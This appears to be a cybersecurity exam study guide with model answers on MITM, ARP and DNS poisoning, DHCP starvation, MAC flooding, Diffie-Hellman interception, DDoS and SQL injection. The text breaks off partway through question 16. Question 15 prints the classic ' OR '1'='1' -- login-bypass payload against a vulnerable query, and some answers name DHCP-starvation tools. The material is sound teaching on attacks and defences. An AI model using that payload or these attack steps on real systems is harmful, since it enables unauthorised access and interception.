<!-- TOC START -->
**Table of Contents** — 15 subtopics · 245 questions

- [Social Engineering & Cyber Attacks (39)](#social-engineering--cyber-attacks-39)
  - [Network & Infrastructure Attacks (MITM, Spoofing, DoS/DDoS, MAC/DNS/DHCP attacks) (21)](#network--infrastructure-attacks-mitm-spoofing-dosddos-macdnsdhcp-attacks-21)
  - [Cyber Attack Overview & Classification (13)](#cyber-attack-overview--classification-13)
  - [Social Engineering Attacks (Phishing & Pharming) (5)](#social-engineering-attacks-phishing--pharming-5)
- [Cryptography (37)](#cryptography-37)
- [Firewalls & Network Defense (28)](#firewalls--network-defense-28)
- [Malware & Security Threats (26)](#malware--security-threats-26)
- [Web Security Vulnerabilities (22)](#web-security-vulnerabilities-22)
- [Authentication & Access Control (19)](#authentication--access-control-19)
  - [Two-Factor / Multi-Factor Authentication (9)](#two-factor--multi-factor-authentication-9)
  - [Digital Signatures & Certificates (7)](#digital-signatures--certificates-7)
  - [Other (LDAP, Password Protection) (3)](#other-ldap-password-protection-3)
- [Security Principles (CIA Triad) (15)](#security-principles-cia-triad-15)
- [Cryptography & Network Security (14)](#cryptography--network-security-14)
  - [GK / English Essay Questions (Off-topic) (6)](#gk--english-essay-questions-off-topic-6)
  - [Cryptography & Network Security Core (5)](#cryptography--network-security-core-5)
  - [Operating System Questions (Misplaced) (2)](#operating-system-questions-misplaced-2)
  - [Software Release Security Practices (1)](#software-release-security-practices-1)
- [Security Protocols (SSL/TLS, HTTPS) (14)](#security-protocols-ssltls-https-14)
- [Cyber Crime & Security (12)](#cyber-crime--security-12)
- [VPN & Tunneling Protocols (IPsec, SSL VPN) (8)](#vpn--tunneling-protocols-ipsec-ssl-vpn-8)
- [Cryptography & Network Security Scenarios (4)](#cryptography--network-security-scenarios-4)
- [Critical Information Infrastructure (CII) & Cyber Governance (3)](#critical-information-infrastructure-cii--cyber-governance-3)
- [Email & Messaging Security (Spam, Phishing) (3)](#email--messaging-security-spam-phishing-3)
- [Buffer Overflow & Software Vulnerabilities (1)](#buffer-overflow--software-vulnerabilities-1)

<!-- TOC END -->

---

# Social Engineering & Cyber Attacks (39)

## Network & Infrastructure Attacks (MITM, Spoofing, DoS/DDoS, MAC/DNS/DHCP attacks) (21)

### 1. Man-in-the-Middle (MitM) Attack: How does a MitM attack occur in banking transactions, and what specific steps should be taken to prevent and mitigate it? *[Combined Bank Assistant Network Engineer 16-10-2026]*

    Answer: A Man-in-the-Middle (MitM) attack occurs when an attacker secretly intercepts, alters, or relays communication between a banking client and the bank server without either party knowing.

    - How MitM Occurs in Banking Transactions:
      - ARP Spoofing: On a local LAN, the attacker sends forged ARP replies linking their MAC address to the default gateway's IP, intercepting all unencrypted local banking traffic.
      - DNS Spoofing / Cache Poisoning: Corrupts DNS records to redirect users typing the bank's URL to a fake phishing server.
      - SSL/TLS Stripping: Downgrades HTTPS connections to unencrypted HTTP, allowing the attacker to read login credentials and transaction OTPs in plain text.
      - Rogue Wi-Fi Hotspots (Evil Twin): An attacker sets up a fake public Wi-Fi access point in public venues to capture mobile banking sessions.
      - Session Hijacking: Stealing active session cookies or authentication tokens to authorize unauthorized transactions.
    - Prevention and Mitigation Steps:
      - Enforce End-to-End TLS 1.3: Mandate strong encryption for all web and mobile banking endpoints, disabling outdated SSL/TLS ciphers.
      - HTTP Strict Transport Security (HSTS): Configure `HSTS` headers with preloading to prevent SSL stripping attacks.
      - Certificate Pinning: Implement SSL certificate / public key pinning in mobile banking apps to block rogue CA certificates and proxies.
      - Dynamic ARP Inspection (DAI) and DHCP Snooping: Enable DAI on enterprise switches to block fake ARP packets.
      - Mutual TLS (mTLS): Require client certificate authentication for critical API transactions between branch systems and core banking servers.
      - Out-of-Band Multi-Factor Authentication: Send one-time passwords (OTP) or transaction signing prompts via separate, encrypted channels.

   The bank-transaction case
   ![An attacker intercepting the traffic between a client and a server in a man-in-the-middle attack](images/mitm-attack-gfg.jpg)

   *In banking the attacker's goal is either to **read** the session cookie and replay it, or to **change** the account number and amount while the transfer is in flight. The countermeasures that actually work are end-to-end TLS with certificate pinning, **transaction signing** or an OTP that names the payee and amount, and out-of-band confirmation by SMS — so changing the payment in transit invalidates the confirmation. (Diagram: GeeksforGeeks, "Man in the Middle Attack".)*

### 2. How does Dynamic ARP Inspection (DAI) help prevent ARP spoofing with the aid of the DHCP snooping binding database? *[Combined Bank Assistant Network Engineer 16-10-2026]*

Answer: Dynamic ARP Inspection (DAI) prevents ARP spoofing on a local switch by intercepting all ARP packets on untrusted switch ports and verifying their IP-to-MAC bindings against the trusted DHCP snooping binding database.

- The ARP Spoofing Problem:
  Because standard ARP is stateless and lacks authentication, any host can broadcast unsolicited ARP replies claiming ownership of another device's IP (e.g. the default gateway), poisoning neighbor ARP caches.
- How DHCP Snooping Builds the Database:
  When DHCP snooping is enabled, the switch tracks DHCP negotiations on untrusted ports and records valid leases (IP address, MAC address, lease time, VLAN, and switch port) into a secure DHCP Snooping Binding Table.
- How DAI Validates ARP Packets:
  - Switch ports are categorized as Trusted (connected to routers, switches, servers) or Untrusted (connected to end-user hosts).
  - All ARP requests and replies arriving on untrusted ports are intercepted by the switch CPU/hardware.
  - DAI compares the sender's MAC and IP address in the ARP packet against the DHCP snooping binding database (or static ARP access-lists for static IPs).
  - If a valid match exists, the ARP packet is forwarded normally.
  - If the binding does not match (or is missing), DAI immediately drops the packet and logs an alert.
- Rate Limiting: DAI also enforces rate-limiting on ARP packets to prevent CPU denial-of-service exhaustion on the switch.

### 3. (b) What is an ARP poisoning attack, and how does it work? *[NPCBL Sub-Assistant Engineer (Cyber Security Analyst) 11.07.2026 (ET: N/A)]*

Answer: ARP poisoning (also called ARP spoofing) is a LAN attack in which the attacker sends forged ARP reply messages to associate their own MAC address with the IP address of another device — usually the default gateway — so that traffic meant for that device is delivered to the attacker instead.

   Why it works
   - ARP has NO authentication. Any host can send an ARP reply at any time, and receiving hosts accept it and update their ARP cache without verification. This design flaw is what the attack exploits.

   How it works step by step
   ```
   NORMAL                              AFTER ARP POISONING
   ------                              -------------------
   Victim 192.168.1.10                 Victim 192.168.1.10
        |                                   |
        | frames go straight                | frames now go to the
        | to the gateway's real MAC         | ATTACKER's MAC
        v                                   v
   Gateway 192.168.1.1                 Attacker 192.168.1.50
                                            |  reads / alters
                                            v  then forwards on
                                       Gateway 192.168.1.1

   The attacker sends unsolicited ARP replies:
      to the victim : "192.168.1.1  is at  AA:BB:CC:DD:EE:FF"   (its own MAC)
      to the gateway: "192.168.1.10 is at  AA:BB:CC:DD:EE:FF"   (its own MAC)
   Both caches are now wrong, so all traffic passes through the attacker.
   ```

   - Step 1 — the attacker joins the same LAN and discovers the victim's IP and the gateway IP.
   - Step 2 — the attacker sends a forged ARP reply to the VICTIM saying "192.168.1.1 (the gateway) is at my MAC address".
   - Step 3 — the attacker sends another forged ARP reply to the GATEWAY saying "192.168.1.10 (the victim) is at my MAC address".
   - Step 4 — both now have poisoned ARP caches. All traffic between them passes through the attacker.
   - Step 5 — the attacker enables IP forwarding so traffic still reaches its destination, which keeps the attack invisible to the user.

   What the attacker gains
   - Reads all unencrypted traffic (sniffing), modifies it in transit, or drops it entirely — this is exactly how a Man-in-the-Middle attack is launched on a LAN.

   Prevention
   - Dynamic ARP Inspection (DAI) on switches — validates ARP packets against the DHCP snooping binding table and drops mismatches. This is the most effective control.
   - DHCP snooping to build that trusted IP-to-MAC binding table.
   - Static ARP entries for critical devices such as servers and the gateway.
   - Port security limiting the MAC addresses per port.
   - Network segmentation with VLANs, so the attack surface is smaller.
   - Encryption (HTTPS, SSH, VPN) — even if traffic is intercepted, it cannot be read.

### 4. What is a Man-in-the-Middle (MITM) attack? Describe two countermeasures to prevent it. *[NPCBL Sub-Assistant Engineer (Cyber Security Analyst) 11.07.2026 (ET: N/A)]*

Answer: A Man-in-the-Middle attack is one in which the attacker secretly positions themselves between two communicating parties, relaying and possibly altering the messages, while both parties believe they are talking directly to each other.

   ![A man-in-the-middle attack: the attacker sits between the two communicating parties, so every message from Alice reaches the attacker first and is relayed on to Bob, and the reply comes back the same way, while both parties believe they are talking directly to each other](images/mitm-attack-gfg.jpg)

   *Neither side sees anything unusual, because the attacker relays every message faithfully — only now it can read and change each one on the way through. (Diagram: GeeksforGeeks, "Man in the Middle (MITM) Attack".)*

   How it is carried out
   - ARP spoofing on a LAN, DNS spoofing, a rogue Wi-Fi access point ("evil twin"), SSL stripping (downgrading HTTPS to HTTP), or session hijacking by stealing a session cookie.

   What the attacker can do
   - Read credentials and card details, modify a transaction (change an account number in a transfer), inject malware, or impersonate either party.

   Two countermeasures

   (a) Strong encryption with certificate validation — HTTPS/TLS
   - When traffic is encrypted end to end, the attacker can still relay it but cannot read or modify it.
   - The server's certificate proves its identity, so an attacker presenting a fake certificate triggers a browser warning.
   - Reinforce with HSTS (forces HTTPS, defeating SSL stripping) and certificate pinning in mobile apps.

   (b) Mutual authentication and a secure network layer
   - Both parties verify each other, not just the client verifying the server — mutual TLS, or a VPN with IPsec.
   - On a LAN, enable Dynamic ARP Inspection and DHCP snooping so the attacker cannot poison ARP caches in the first place.
   - Avoid open public Wi-Fi for sensitive work, or always tunnel through a VPN.

   - Additional controls: multi-factor authentication (a stolen password is not enough), DNSSEC against DNS spoofing, and user training to never click through certificate warnings.

### 5. What is a DoS attack? Explain the mechanism of a DDoS attack and how it differs from a simple DoS attack. *[NPCBL Sub-Assistant Engineer (Cyber Security Analyst) 11.07.2026 (ET: N/A)]*

Answer: A DoS (Denial of Service) attack aims to make a service unavailable to its legitimate users by exhausting its resources — bandwidth, CPU, memory or connection table.

   Mechanism of a DDoS (Distributed Denial of Service) attack
   ![A DDoS attack: the attacker controls a command-and-control server, which commands a botnet of thousands of compromised machines, and all of them send traffic to the single victim server at the same time](images/ddos-botnet-gfg.png)

   *The attacker never touches the victim directly. Traffic arrives from thousands of real, unrelated IP addresses at once, which is exactly why a DDoS cannot be stopped by blocking one source. (Diagram: GeeksforGeeks, "Denial of Service and Prevention".)*
   - Step 1 — the attacker infects thousands of internet-connected machines (PCs, routers, IoT cameras) with malware, forming a botnet.
   - Step 2 — the bots connect to a command-and-control server and wait.
   - Step 3 — on command, every bot floods the target simultaneously.
   - Step 4 — the target's bandwidth or connection capacity is exhausted, and legitimate users cannot get through.

   Types of DDoS
   - Volumetric — UDP flood, ICMP flood, DNS amplification. Saturates bandwidth.
   - Protocol attacks — SYN flood, Ping of Death. Exhausts the connection table.
   - Application layer — HTTP flood, Slowloris. Exhausts the web server with legitimate-looking requests.

   DoS vs DDoS

   | Point | DoS | DDoS |
   |---|---|---|
   | Number of sources | One machine | Thousands, a botnet |
   | Traffic volume | Limited | Massive, can exceed 1 Tbps |
   | Blocking difficulty | Easy — block one IP | Very hard — traffic comes from everywhere |
   | Traceability | The single source can be traced | Real attacker is hidden behind the bots |
   | Detection | Easier | Harder, traffic looks distributed and legitimate |
   | Impact | Limited, often survivable | Can take down large services entirely |

   Mitigation
   - Rate limiting and traffic filtering, a DDoS protection service or scrubbing centre (Cloudflare, Akamai), CDN to absorb volume, anycast distribution, adequate over-provisioned bandwidth, SYN cookies against SYN floods, and an incident response plan agreed with the ISP in advance.

### 6. What is a Man-inThe Middle (MitM) attack? How can it be prevented? *[BPSC (Ministry of Food) Network/Website Manager (CSE) 21.05.2025 CMPCT 1337 (ET: N/A)]*

Answer: A Man-in-the-Middle attack is one where the attacker inserts themselves between two parties, intercepting and possibly altering their communication while both believe they are talking directly to each other.

   Common techniques used
   - ARP spoofing on a LAN — poisoning ARP caches so traffic routes through the attacker.
   - DNS spoofing — returning a false IP for a domain name.
   - Rogue access point — a fake Wi-Fi hotspot named like a legitimate one.
   - SSL stripping — silently downgrading an HTTPS connection to plain HTTP.
   - Session hijacking — stealing a session cookie to impersonate a logged-in user.

   Prevention

   Encryption and authentication
   - Use HTTPS/TLS everywhere, and validate certificates properly. Never click through a certificate warning.
   - HSTS so browsers refuse to fall back to HTTP.
   - Certificate pinning in mobile banking apps.
   - VPN with IPsec for remote access, so the whole channel is encrypted.
   - Mutual authentication — both sides prove identity, not just the server.

   Network controls
   - Dynamic ARP Inspection and DHCP snooping on switches to stop ARP poisoning.
   - Static ARP entries for the gateway and critical servers.
   - DNSSEC to authenticate DNS responses.
   - WPA3 / WPA2-Enterprise on wireless, and avoid open public Wi-Fi.

   Application and user level
   - Multi-factor authentication — an intercepted password alone is useless.
   - Short session timeouts and secure, HttpOnly cookies.
   - User awareness — check the domain name, avoid public Wi-Fi for banking, and never ignore browser security warnings.

### 7. How to attack DHCP server in MIMA? *[Titas Gas Assistant Engineer (CSE) 24.05.2024 CMPCT 416 (ET: BUET)]*

Answer: The question asks how DHCP is abused to set up a Man-in-the-Middle Attack. The technique has two stages: DHCP starvation, then a rogue DHCP server.

   Stage 1 — DHCP starvation
   - The attacker floods the legitimate DHCP server with thousands of DHCPDISCOVER requests, each with a randomly generated spoofed MAC address.
   - The server allocates a lease to every one of these fake clients, and its address pool is exhausted within seconds.
   - Legitimate clients can no longer obtain an IP address.

   Stage 2 — rogue DHCP server
   - The attacker now runs their own DHCP server on the LAN.
   - When a real client sends a DHCPDISCOVER, only the rogue server can answer.
   - The rogue server hands out a valid IP address but sets the default gateway and the DNS server to the attacker's own machine.

   ```
   STEP 1 - starve the real server
     Attacker ---- flood of DHCPDISCOVER with random spoofed MACs ---->  Real DHCP server
                                                                         (address pool
                                                                          exhausted)

   STEP 2 - put a rogue server in its place
     New client ---- DHCPDISCOVER ---->  Rogue DHCP server (the attacker)
     New client <--- DHCPOFFER with:  gateway = ATTACKER's IP
                                      DNS     = ATTACKER's IP

   STEP 3 - the client now sends everything through the attacker
     Client --> Attacker (acting as gateway and DNS) --> real Gateway --> Internet
                   ^ reads and can modify all traffic = MITM
   ```

   Result — Man-in-the-Middle established
   - Every packet the client sends to the internet now goes to the attacker first, who can sniff, modify or redirect it. Poisoned DNS settings also let the attacker send the victim to fake websites.

   Prevention
   - DHCP snooping on switches — mark only the port facing the real DHCP server as "trusted"; DHCP offers arriving on untrusted ports are dropped, which blocks the rogue server entirely.
   - Rate limiting DHCP messages on untrusted ports, for example `ip dhcp snooping limit rate 15`, which stops the starvation flood.
   - Port security limiting MAC addresses per port, so thousands of spoofed MACs cannot originate from one port.
   - Dynamic ARP Inspection, which builds on the DHCP snooping binding table.
   - 802.1X port authentication so unauthorised devices cannot join the LAN at all.

### 8. Describe a man-in the middle attack on the Diffie-Hellman key exchange protocol in which the adversary generates two public key pairs for the attack. *[Bangladesh Bank Assistant Programmer 03.02.2023 CMPCT 434 (ET: BIBM)]*

Answer: Diffie-Hellman lets two parties agree a shared secret over an insecure channel, but in its basic form it provides NO AUTHENTICATION. That is exactly the weakness the attack exploits.

    Normal Diffie-Hellman
    - Public parameters: a prime `p` and a generator `g`.
    - Alice picks a secret `a` and sends `A = gᵃ mod p`.
    - Bob picks a secret `b` and sends `B = gᵇ mod p`.
    - Both compute the shared key `K = gᵃᵇ mod p`.

    The MITM attack with two key pairs
    ```
    Alice (secret a)        Mallory (secrets m1, m2)        Bob (secret b)
         |                          |                            |
         |---- A = g^a mod p ------>|                            |
         |                          |---- M1 = g^m1 mod p ------>|
         |                          |<--- B  = g^b  mod p -------|
         |<--- M2 = g^m2 mod p -----|                            |
         |                          |                            |
    Alice computes                                         Bob computes
      K1 = (M2)^a = g^(m2*a)                                 K2 = (M1)^b = g^(m1*b)

    Mallory computes BOTH:
      K1 = A^m2 = g^(a*m2)        (shared with Alice)
      K2 = B^m1 = g^(b*m1)        (shared with Bob)

    Result: Alice encrypts with K1, Mallory decrypts with K1, re-encrypts with K2
            and forwards to Bob. Neither Alice nor Bob ever learns that the key
            they hold is shared with Mallory, not with each other.
    ```

    - Step 1 — Alice sends `A = gᵃ mod p`, intended for Bob. Mallory intercepts it.
    - Step 2 — Mallory generates her FIRST key pair with secret `m1`, and sends `M1 = g^m1 mod p` to Bob, pretending to be Alice.
    - Step 3 — Bob sends `B = gᵇ mod p`, intended for Alice. Mallory intercepts it too.
    - Step 4 — Mallory generates her SECOND key pair with secret `m2`, and sends `M2 = g^m2 mod p` to Alice, pretending to be Bob.

    Resulting keys
    - Alice computes `K1 = (M2)ᵃ = g^(m2·a) mod p` — she believes this is shared with Bob.
    - Mallory computes the same `K1 = (A)^m2 = g^(a·m2) mod p`.
    - Bob computes `K2 = (M1)ᵇ = g^(m1·b) mod p` — he believes this is shared with Alice.
    - Mallory computes the same `K2 = (B)^m1 = g^(b·m1) mod p`.

    Result
    - Two separate secure channels now exist: Alice ↔ Mallory using K1, and Mallory ↔ Bob using K2.
    - Mallory decrypts everything Alice sends with K1, reads or alters it, re-encrypts with K2 and forwards to Bob. Neither party notices.

    Why it succeeds
    - Plain Diffie-Hellman authenticates nobody. Alice has no way to verify that `M2` really came from Bob.

    Prevention
    - Authenticated Diffie-Hellman — sign the exchanged values with a digital signature (this is what TLS does, using the server's certificate).
    - Station-to-Station protocol, which adds mutual signature verification.
    - Certificates from a trusted CA to bind a public key to an identity.
    - Pre-shared keys or a password-authenticated key exchange for closed systems.

### 9. What is MAC flooding? How to prevent MAC flooding? *[Teletalk Assistant Manager (IT) 2023 CMPCT 466 (ET: N/A)], [Telephone Shilpa Sangstha Ltd. (TSS) Assistant Programmer 2022 CMPCT 717 (ET: N/A)], [BTCL Assistant Engineer (CSE) 10.01.2017]*

Answer: MAC flooding is a Layer 2 attack in which the attacker floods a switch with frames carrying thousands of fake source MAC addresses, overflowing the switch's CAM table (MAC address table).

    How it works
    - A switch learns which MAC address is on which port and stores it in the CAM table, which has a fixed size.
    - The attacker sends a rapid stream of frames with randomly generated source MAC addresses.
    - The CAM table fills up, and legitimate MAC-to-port mappings are pushed out.
    - When the switch receives a frame for a destination it no longer has in the table, it must flood it out of every port — behaving like a hub.
    - The attacker now receives copies of traffic meant for other hosts and can sniff it.

    ```
    STEP 1 - fill the switch's CAM table
      Attacker ---- thousands of frames with random fake source MACs ----> Switch
                                                                  CAM table (limited
                                                                  size) is now full

    STEP 2 - the switch fails open
      A real frame arrives. The switch cannot find the destination MAC in its
      full table, so it FLOODS the frame out of every port, exactly like a hub.

      Switch ---> Port 1 (victim)
             ---> Port 2 (attacker)   <- the attacker now sees traffic
             ---> Port 3 ...             that was never meant for it

    PREVENTION
      - Port security: limit the number of MAC addresses learned per port
      - 802.1X authentication on each port
      - Static / sticky MAC entries on critical ports
      - Monitoring for a sudden surge of new MAC addresses
    ```

    Impact
    - Loss of confidentiality — the attacker sniffs traffic that was previously switched privately.
    - Performance degradation, since the switch broadcasts everything.
    - It is often the first step towards a Man-in-the-Middle attack.

    Prevention
    - Port security — the primary defence. Limit the number of MAC addresses learned per port (`switchport port-security maximum 2`) and define a violation action (shutdown, restrict or protect).
    - Sticky MAC — bind the first learned MAC to the port permanently.
    - 802.1X port authentication so unauthorised devices cannot connect at all.
    - VLAN segmentation to limit the blast radius.
    - Disable unused ports and put them in an unused VLAN.
    - DHCP snooping and Dynamic ARP Inspection alongside, since these attacks are usually combined.
    - Monitoring — alert on abnormal CAM table growth.
    - Encryption so that even sniffed traffic is unreadable.

### 10. What is DHCP starvation and how DHCP starvation work with diagram? Write down the related attack introduced by DHCP starvation? *[BDCCL Assistant Manager (Cyber Security) 14.10.2022 CMPCT 753 (ET: N/A)]*

Answer: DHCP starvation is a denial-of-service attack in which the attacker exhausts the DHCP server's pool of IP addresses by flooding it with requests carrying spoofed MAC addresses, so legitimate clients can no longer obtain an address.

    How it works
    ```
    STEP 1   Attacker floods DHCPDISCOVER messages, each with a different
             random spoofed MAC address
                 Attacker  ---->  DHCP Server

    STEP 2   The server allocates a lease to every request, believing each one
             is a different new device
                 DHCP Server: lease 1, lease 2, lease 3 ... lease N

    STEP 3   The address pool is EXHAUSTED
                 A genuine new client asks for an address and gets nothing
                 -> Denial of Service

    STEP 4   The attacker now starts a ROGUE DHCP server and answers instead,
             handing out itself as the gateway and the DNS server
                 -> every new client's traffic flows through the attacker
                 -> this is the related attack: ROGUE DHCP / MAN-IN-THE-MIDDLE

    DEFENCE   DHCP snooping on the switch (trust only the port where the real
              server lives), port security, and rate-limiting DHCP messages.
    ```

    - Step 1 — the attacker runs a tool (Yersinia, dhcpstarv) that sends thousands of DHCPDISCOVER messages, each with a different randomly generated source MAC address.
    - Step 2 — the DHCP server treats each as a new client and reserves an address for it.
    - Step 3 — within seconds the entire scope is leased out to non-existent clients.
    - Step 4 — a real client requesting an address gets no offer, so it cannot join the network.

    Related attack introduced by DHCP starvation — the Rogue DHCP Server attack
    - Starvation alone is only a denial of service. Its real purpose is to clear the way for a rogue server.
    - Once the legitimate server is exhausted, the attacker starts their own DHCP server on the LAN.
    - It answers clients with a valid IP but sets the default gateway and DNS server to the attacker's machine.
    - Every packet the client sends now passes through the attacker — a full Man-in-the-Middle attack, enabling sniffing, traffic modification and DNS-based redirection to fake sites.

    Prevention
    - DHCP snooping — mark only the port facing the real DHCP server as trusted; DHCP OFFER and ACK messages arriving on untrusted ports are dropped, blocking the rogue server.
    - Rate limiting DHCP messages on untrusted ports (`ip dhcp snooping limit rate 15`), which stops the starvation flood itself.
    - Port security limiting MAC addresses per port, so thousands of spoofed MACs cannot come from one port.
    - 802.1X authentication so unauthorised devices never reach the LAN.
    - Dynamic ARP Inspection built on the DHCP snooping binding table.

### 11. What is MAC flooding attack? What is the impact of this switch? *[BDCCL Assistant Manager (Cyber Security) 14.10.2022 CMPCT 753 (ET: N/A)]*

Answer: MAC flooding is an attack that overflows a switch's CAM (MAC address) table by sending a rapid stream of frames with thousands of forged source MAC addresses.

    How the attack works
    - A switch normally learns which MAC address sits on which port and stores that mapping in a fixed-size CAM table.
    - The attacker sends frames with randomly generated source MACs, filling the table completely.
    - Legitimate entries are evicted to make room.

    Impact on the switch
    - Fails open into hub mode — when the switch receives a frame for a destination no longer in its CAM table, it must flood the frame out of every port. The switch effectively stops switching and starts broadcasting.
    - Loss of confidentiality — the attacker now receives copies of traffic intended for other hosts and can sniff passwords, emails and session cookies.
    - Performance degradation — every frame is broadcast, wasting bandwidth on all ports and increasing CPU load on every connected host.
    - CPU and memory exhaustion on the switch itself.
    - Gateway to further attacks — sniffed traffic enables session hijacking and Man-in-the-Middle attacks; it is often combined with ARP spoofing.
    - Possible network instability or crash in extreme cases.

    Prevention
    - Port security with a maximum MAC count per port and a violation action of `shutdown` or `restrict`.
    - Sticky MAC learning so the first learned address is bound to the port.
    - 802.1X port-based authentication.
    - VLAN segmentation to limit exposure, and disabling unused ports.
    - Traffic monitoring to alert on abnormal CAM table growth.
    - Encryption so sniffed traffic remains unreadable even if the attack succeeds.

### 12. What is Denial of Service (DoS) is and NAT? *[NSDA Assistant Maintenance Engineer 04.03.2022 CMPCT 659 (ET: N/A)]*

Answer:

    DoS (Denial of Service)
    - An attack that makes a service unavailable to its legitimate users by exhausting bandwidth, CPU, memory or the connection table.
    - Methods: SYN flood, UDP flood, ICMP flood, Ping of Death, Slowloris, HTTP flood.
    - DDoS is the distributed version, launched from a botnet of thousands of machines, which makes it far harder to filter.
    - It attacks the availability leg of the CIA triad — no data is stolen or changed, but nobody can use the service.
    - Mitigation: rate limiting, firewall and IPS filtering, DDoS scrubbing services, CDN, SYN cookies.

    NAT (Network Address Translation)
    - A technique that maps private IP addresses inside a network to one or more public IP addresses at the router, so many internal devices can share a single public IP.
    - Types: Static NAT (one-to-one fixed), Dynamic NAT (one-to-one from a pool), and PAT / NAT overload (many-to-one using different port numbers — the form used in every home router).
    - Benefits: conserves scarce IPv4 addresses, and hides the internal network structure, which gives a degree of security because internal hosts are not directly reachable from the internet.
    - Drawback: breaks end-to-end connectivity, which complicates VoIP, peer-to-peer applications and some VPNs.

    - The two are unrelated topics: DoS is an attack, NAT is an addressing technique — though NAT does incidentally shield internal hosts from being targeted directly.

### 13. What do you understand by DOS attack and Man-in-the-middle attack? Please explain how it can be occurred? *[BPSC (Ministry of Home Affairs) Assistant Database Administrator (CSE) 2022 CMPCT 667 (ET: N/A)]*

Answer:

    DoS attack
    - An attack that denies legitimate users access to a service by exhausting its resources.

    How it occurs
    - SYN flood — the attacker sends thousands of TCP SYN packets with spoofed source addresses. The server allocates a connection entry and replies SYN-ACK, but the final ACK never arrives. The half-open connection table fills and no new connection can be accepted.
    - UDP / ICMP flood — raw volume saturates the target's bandwidth.
    - Amplification — a small spoofed request to a DNS or NTP server produces a large reply directed at the victim, multiplying the attacker's bandwidth many times.
    - Application layer — Slowloris holds many connections open with partial HTTP requests, exhausting the web server's worker threads with very little traffic.

    Man-in-the-Middle attack
    - The attacker secretly relays communication between two parties who believe they are talking directly.

    How it occurs
    - ARP spoofing — forged ARP replies poison the victim's and the gateway's caches so traffic flows through the attacker.
    - Rogue Wi-Fi access point — a fake hotspot with a familiar name; everything the victim sends passes through it.
    - DNS spoofing — a false DNS answer sends the victim to the attacker's server.
    - SSL stripping — the attacker silently downgrades HTTPS to HTTP so traffic can be read.
    - Session hijacking — a stolen session cookie lets the attacker impersonate a logged-in user.

    Prevention summary
    - Against DoS: rate limiting, filtering, DDoS protection services, SYN cookies, adequate bandwidth.
    - Against MITM: HTTPS with certificate validation, HSTS, VPN, Dynamic ARP Inspection, DHCP snooping, DNSSEC, and multi-factor authentication.

### 14. What do you mean by a DNS poisoning attack, and how does it work? *[GTCL Assistant Engineer (CSE) 2022 CMPCT 685 (ET: BUET)]*

Answer: DNS poisoning (also called DNS cache poisoning or DNS spoofing) is an attack in which false address records are inserted into a DNS resolver's cache, so that users who type a legitimate domain name are silently sent to the attacker's server.

    How it works
    ```
    NORMAL                               AFTER DNS CACHE POISONING
    ------                               -------------------------
    User types bank.com                  User types bank.com
         |                                    |
         v                                    v
    DNS resolver  -> asks the real        DNS resolver with a POISONED cache
         |           name servers              |  returns the ATTACKER's IP
         v                                     v
    Real bank server 203.0.113.9          Fake bank site 198.51.100.7
                                               |
                                          looks identical,
                                          steals the login

    How the cache gets poisoned: the attacker races the real name server and
    gets a forged reply accepted first, so the wrong IP is stored and served
    to every user of that resolver until the TTL expires.

    Defence: DNSSEC (signed records), randomised source ports and query IDs,
             short TTLs on critical records, DNS over TLS/HTTPS.
    ```

    - Step 1 — the user's resolver does not have `bank.com` in its cache, so it queries an authoritative server.
    - Step 2 — the attacker floods the resolver with forged DNS responses, guessing the query's transaction ID and source port.
    - Step 3 — if a forged reply arrives before the genuine one and the ID matches, the resolver accepts it and CACHES the false IP address.
    - Step 4 — every user of that resolver is now sent to the attacker's server for the whole TTL of the record, even though they typed the correct address.

    Other ways it is achieved
    - Compromising the DNS server itself, altering the local `hosts` file with malware, or a rogue DHCP server handing out a malicious DNS server address.

    Impact
    - Credential theft through pharming (a perfect-looking fake banking site), malware distribution, traffic interception, and censorship or redirection.
    - It is more dangerous than phishing because the victim does nothing wrong — the URL in the address bar is genuine.

    Prevention
    - DNSSEC — digitally signs DNS records so a forged response fails validation. This is the real fix.
    - Randomised source ports and transaction IDs, making the guessing attack impractical.
    - DNS over HTTPS (DoH) or DNS over TLS (DoT) to encrypt DNS queries.
    - Keep resolver software patched, restrict recursion to internal clients, and use trusted resolvers.
    - HTTPS with certificate validation — even if the DNS is poisoned, the attacker cannot present a valid certificate for the real domain.

### 15. What is DDoS and SQL Injection attack? *[Sonali Bank Ltd. Officer IT 2021 CMPCT 909 (ET: N/A)]*

Answer:

    DDoS (Distributed Denial of Service)
    - An attack that floods a target service from thousands of compromised machines — a botnet — so that legitimate users cannot access it.
    - Types: volumetric (UDP flood, DNS amplification), protocol (SYN flood), application layer (HTTP flood, Slowloris).
    - It attacks availability — nothing is stolen or altered, but the service is unusable.
    - Mitigation: DDoS scrubbing services, CDN, rate limiting, SYN cookies, over-provisioned bandwidth.

    SQL Injection
    - A web attack in which the attacker inserts malicious SQL code into an input field, so the database executes commands the developer never intended.
    - It works when user input is concatenated directly into a SQL query without validation.

    Example
    ```sql
    -- Vulnerable code
    query = "SELECT * FROM users WHERE username='" + input + "' AND password='" + pass + "'";

    -- Attacker enters this as the username:
    ' OR '1'='1' --

    -- The query becomes:
    SELECT * FROM users WHERE username='' OR '1'='1' --' AND password=''
    ```
    - `'1'='1'` is always true and `--` comments out the password check, so the attacker logs in without any password.

    Impact
    - Authentication bypass, reading the entire database, modifying or deleting records, and in some configurations executing operating system commands.

    Prevention
    - Parameterised queries / prepared statements — the single most effective fix, because data is never treated as code.
    - Stored procedures with parameters, input validation and whitelisting.
    - Least-privilege database accounts — the web application should never connect as `root` or `sa`.
    - Web Application Firewall as an additional layer, and generic error messages so the database structure is not revealed.

   Two different attack families
   ![A botnet of compromised machines flooding a target server with traffic in a distributed denial-of-service attack](images/ddos-botnet-gfg.png)

   ***DDoS** is an availability attack: thousands of compromised machines (a **botnet**) flood a target at once, so the traffic cannot simply be blocked by IP. **SQL injection** is a confidentiality and integrity attack: malicious SQL is slipped into an input field and executed by the database. One drowns the service, the other walks in through the front door. (Diagram: GeeksforGeeks, "Botnet in Computer Networks".)*

   ![An SQL injection attack: the attacker types SQL into a web form, the application pastes it straight into its query, and the database returns data it should never have exposed](images/sql-injection-gfg.webp)

   *The fix for SQL injection is always the same — **parameterised queries (prepared statements)**, plus input validation and least-privilege database accounts. (Diagram: GeeksforGeeks, "SQL Injection".)*

### 16. Explain ARP Spoofing attack with diagram. Why ARP spoofing attacker used to launch Man-in-the-Middle attack. *[SGFL Assistant General Engineer 2021 CMPCT 936 (ET: BUET)]*

Answer: ARP spoofing is an attack in which forged ARP reply messages are sent on a LAN to bind the attacker's MAC address to another host's IP address, so traffic for that host is delivered to the attacker.

    Diagram
    ```
    BEFORE                                AFTER ARP SPOOFING
    ------                                ------------------
    Victim 192.168.1.10                   Victim 192.168.1.10
